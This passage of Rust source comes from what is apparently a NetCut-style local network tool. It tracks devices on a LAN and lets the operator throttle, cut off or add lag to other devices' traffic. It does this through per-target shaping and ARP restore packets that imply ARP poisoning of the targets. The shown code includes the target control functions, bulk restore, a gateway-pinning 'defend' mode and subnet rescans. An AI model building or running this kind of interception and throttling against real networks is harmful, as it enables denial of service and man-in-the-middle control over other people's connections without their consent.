                h.last_seen_ms = now_ms();
                if !ip.is_empty() && h.ip != ip {
                    h.ip = ip.to_string();
                }
                if rtt > 0 {
                    h.rtt_ms = rtt;
                }
                // A name can learn the vendor once the row already exists.
                if h.vendor == "Unknown" && !h.hostname.is_empty() {
                    if let Some(m) = net::parse_mac(mac) {
                        if let Some(v) = oui::vendor_for(&m, &h.hostname) {
                            let kind = oui::device_kind(&v).to_string();
                            h.vendor = v;
                            if h.kind == "device" {
                                h.kind = kind;
                            }
                        }
                    }
                }
            }
        }

        // Keep target IPs in sync.
        if let Some(t) = inner.targets.get_mut(mac) {
            if !ip.is_empty() {
                t.ip = ip.to_string();
            }
        }
    }

    fn set_hostname(&self, ip: &str, mac: &str, hostname: &str) {
        if hostname.is_empty() {
            return;
        }
        store::remember_hostname(mac, hostname);
        let mut inner = self.inner.lock();
        if let Some(h) = inner.hosts.get_mut(mac) {
            // Do not let a late, worse answer overwrite a good name.
            if h.hostname.is_empty() {
                h.hostname = hostname.to_string();
            }
            if !ip.is_empty() {
                h.ip = ip.to_string();
            }
            if h.vendor == "Unknown" || h.vendor.is_empty() {
                if let Some(m) = net::parse_mac(mac) {
                    if let Some(v) = oui::vendor_for(&m, hostname) {
                        let kind = oui::device_kind(&v).to_string();
                        h.vendor = v;
                        if h.kind == "device" {
                            h.kind = kind;
                        }
                    }
                }
            }
        } else {
            drop(inner);
            self.touch_host(ip, mac, 0);
            let mut inner = self.inner.lock();
            if let Some(h) = inner.hosts.get_mut(mac) {
                h.hostname = hostname.to_string();
            }
        }
    }

    // -- public control surface ---------------------------------------------

    pub fn devices(&self) -> Vec<Host> {
        let inner = self.inner.lock();
        let mut out: Vec<Host> = inner.hosts.values().cloned().collect();

        // Project live target state onto the host rows.
        let mut projected = Vec::with_capacity(out.len());
        for mut h in out.drain(..) {
            if let Some(t) = inner.targets.get(&h.mac) {
                h.speed = t.shaper.speed;
                h.cut = t.active && t.shaper.speed == 0;
                h.lag_in = t.shaper.lag_in_ms;
                h.lag_out = t.shaper.lag_out_ms;
            }
            projected.push(h);
        }

        projected.sort_by(|a, b| {
            b.is_gateway
                .cmp(&a.is_gateway)
                .then(b.is_self.cmp(&a.is_self))
                .then(a.ip_sort_key().cmp(&b.ip_sort_key()))
                .then(a.mac.cmp(&b.mac))
        });
        projected
    }

    pub fn status(&self) -> EngineStatus {
        let inner = self.inner.lock();
        let rx = self.rx.load(Ordering::Relaxed);
        let tx = self.tx.load(Ordering::Relaxed);
        EngineStatus {
            running: inner.adapter.is_some(),
            adapter: inner.adapter.clone(),
            gateway_ip: inner.gateway_ip.to_string(),
            gateway_mac: net::mac_to_string(&inner.gateway_mac),
            self_mac: net::mac_to_string(&inner.self_mac),
            self_ip: inner.self_ip.to_string(),
            host_count: inner.hosts.len(),
            target_count: inner.targets.values().filter(|t| t.active).count(),
            lock_new: inner.lock_new,
            defend: inner.defend,
            rx_packets: rx,
            tx_packets: tx,
            dropped_packets: self.dropped.load(Ordering::Relaxed),
            throughput_bps: inner.throughput,
            oui_entries: oui::table_len(),
            error: inner.error.clone(),
        }
    }

    /// Recomputes the smoothed throughput figure shown in the header.
    pub fn tick_throughput(&self) {
        let mut inner = self.inner.lock();
        let elapsed = inner.window_start.elapsed().as_secs_f64();
        if elapsed < 0.4 {
            return;
        }
        let bits = inner.bytes_window as f64 * 8.0;
        let instant = (bits / elapsed) as u64;
        // Exponential moving average keeps the number readable.
        inner.throughput = if inner.throughput == 0 {
            instant
        } else {
            (inner.throughput as f64 * 0.6 + instant as f64 * 0.4) as u64
        };
        inner.bytes_window = 0;
        inner.window_start = Instant::now();
    }

    pub fn set_speed(&self, mac: &str, speed: u8) -> Result<(), String> {
        if !self.is_attached() {
            return Err("Not attached to an adapter".into());
        }
        let speed = speed.min(100);
        let mut inner = self.inner.lock();

        let host = inner
            .hosts
            .get(mac)
            .cloned()
            .ok_or_else(|| format!("Unknown device {mac}"))?;
        if host.is_gateway {
            return Err("Refusing to throttle the gateway".into());
        }
        if host.is_self {
            return Err("Refusing to throttle this device".into());
        }

        match inner.targets.get_mut(mac) {
            Some(t) => {
                t.shaper.speed = speed;
                t.shaper.tokens_in = 0.0;
                t.shaper.tokens_out = 0.0;
                t.shaper.last_tick = Instant::now();
                t.active = speed < 100 || t.shaper.lag_in_ms > 0 || t.shaper.lag_out_ms > 0;
                if !t.active {
                    t.shaper.queue_in.clear();
                    t.shaper.queue_out.clear();
                }
                t.ip = host.ip.clone();
            }
            None => {
                let mut shaper = Shaper::new();
                shaper.speed = speed;
                inner.targets.insert(
                    mac.to_string(),
                    Target {
                        ip: host.ip.clone(),
                        shaper,
                        active: speed < 100,
                    },
                );
            }
        }

        drop(inner);
        store::log_event("speed", mac, &host.ip, &format!("{speed}%"));
        Ok(())
    }

    pub fn set_lag(&self, mac: &str, inbound: Option<u32>, outbound: Option<u32>) -> Result<(), String> {
        if !self.is_attached() {
            return Err("Not attached to an adapter".into());
        }
        let mut inner = self.inner.lock();
        let host = inner
            .hosts
            .get(mac)
            .cloned()
            .ok_or_else(|| format!("Unknown device {mac}"))?;

        let entry = inner.targets.entry(mac.to_string()).or_insert_with(|| Target {
            ip: host.ip.clone(),
            shaper: Shaper::new(),
            active: false,
        });
        if let Some(v) = inbound {
            entry.shaper.lag_in_ms = v.min(5000);
        }
        if let Some(v) = outbound {
            entry.shaper.lag_out_ms = v.min(5000);
        }
        entry.active = entry.shaper.speed < 100
            || entry.shaper.lag_in_ms > 0
            || entry.shaper.lag_out_ms > 0;
        if !entry.active {
            entry.shaper.queue_in.clear();
            entry.shaper.queue_out.clear();
        }
        let detail = format!("in={}ms out={}ms", entry.shaper.lag_in_ms, entry.shaper.lag_out_ms);
        drop(inner);
        store::log_event("lag", mac, &host.ip, &detail);
        Ok(())
    }

    pub fn reset_target(&self, mac: &str) -> Result<(), String> {
        let mut inner = self.inner.lock();
        if let Some(t) = inner.targets.remove(mac) {
            drop(inner);
            self.restore_one(mac, &t);
            store::log_event("restore", mac, &t.ip, "reset");
        }
        Ok(())
    }

    fn restore_one(&self, mac: &str, target: &Target) {
        let Some(cap) = self.capture.lock().clone() else {
            return;
        };
        let (gw_ip, gw_mac, gw_known) = {
            let inner = self.inner.lock();
            (inner.gateway_ip, inner.gateway_mac, inner.gateway_mac_known)
        };
        if !gw_known {
            return;
        }
        let Some(vmac) = net::parse_mac(mac) else {
            return;
        };
        let Ok(vip) = target.ip.parse::<Ipv4Addr>() else {
            return;
        };
        for _ in 0..4 {
            let _ = cap.send(&net::arp_restore(gw_mac, gw_ip, vmac, vip));
            let _ = cap.send(&net::arp_restore(vmac, vip, gw_mac, gw_ip));
        }
    }

    pub fn reset_all(&self) {
        let targets: Vec<(String, Target)> = {
            let mut inner = self.inner.lock();
            let all: Vec<(String, Target)> = inner
                .targets
                .drain()
                .map(|(k, v)| (k, v))
                .collect();
            all
        };
        for (mac, t) in targets {
            self.restore_one(&mac, &t);
            store::log_event("restore", &mac, &t.ip, "bulk restore");
        }
    }

    pub fn set_lock_new(&self, on: bool) {
        let mut inner = self.inner.lock();
        inner.lock_new = on;
        if on {
            inner.known_before_lock = inner.hosts.keys().cloned().collect();
        } else {
            inner.known_before_lock.clear();
        }
        drop(inner);
        store::log_event("lock_new", "", "", if on { "enabled" } else { "disabled" });
    }

    pub fn set_defend(&self, on: bool) {
        let mut inner = self.inner.lock();
        inner.defend = on;
        // Re-pin the gateway MAC at the moment protection is engaged.
        if on {
            inner.gateway_mac_known = !net::is_zero(&inner.gateway_mac);
        }
        let if_index = inner.adapter.as_ref().map(|a| a.if_index).unwrap_or(0);
        let gw_ip = inner.gateway_ip.to_string();
        let gw_mac = net::mac_to_string(&inner.gateway_mac);
        let pinned = inner.gateway_mac_known && !net::is_zero(&inner.gateway_mac);
        drop(inner);

        if pinned {
            if on {
                // Pin the real gateway mapping so foreign poison is ignored.
                let _ = adapter::set_static_neighbor(if_index, &gw_ip, &gw_mac);
            } else {
                let _ = adapter::clear_static_neighbor(if_index, &gw_ip);
            }
        }
        store::log_event("defend", &gw_mac, &gw_ip, if on { "enabled" } else { "disabled" });
    }

    pub fn bridge_alert(&self) -> Result<(), String> {
        // Diagnostic ping validating the gateway path and adapter binding.
        let (gw, self_ip) = {
            let inner = self.inner.lock();
            (inner.gateway_ip.to_string(), inner.self_ip.to_string())
        };
        if gw.is_empty() || gw == "0.0.0.0" {
            return Err("No gateway discovered".into());
        }
        let out = Command::new("ping")
            .args(["-n", "1", "-w", "800", &gw])
            .creation_flags(CREATE_NO_WINDOW)
            .output()
            .map_err(|e| e.to_string())?;
        if out.status.success() {
            Ok(())
        } else {
            Err(format!("Gateway unreachable from {self_ip}"))
        }
    }

    pub fn trigger_rescan(self: &Arc<Self>) {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            engine.refresh_adapters();
            {
                let mut inner = engine.inner.lock();
                inner.scan_cursor = 1;
                inner.next_name_sweep = Instant::now();
            }
            // Burst-sweep the subnet so new/missed devices answer immediately.
            for _ in 0..10 {
                engine.scan_round();
            }
            engine.probe_services();
            engine.resolve_names();
        });
    }
}

impl Host {
    fn ip_sort_key(&self) -> u32 {
        self.ip.parse::<Ipv4Addr>().map(u32::from).unwrap_or(u32::MAX)
    }
}

fn now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

fn local_hostname() -> String {
    std::env::var("COMPUTERNAME").unwrap_or_else(|_| "This device".into())
}
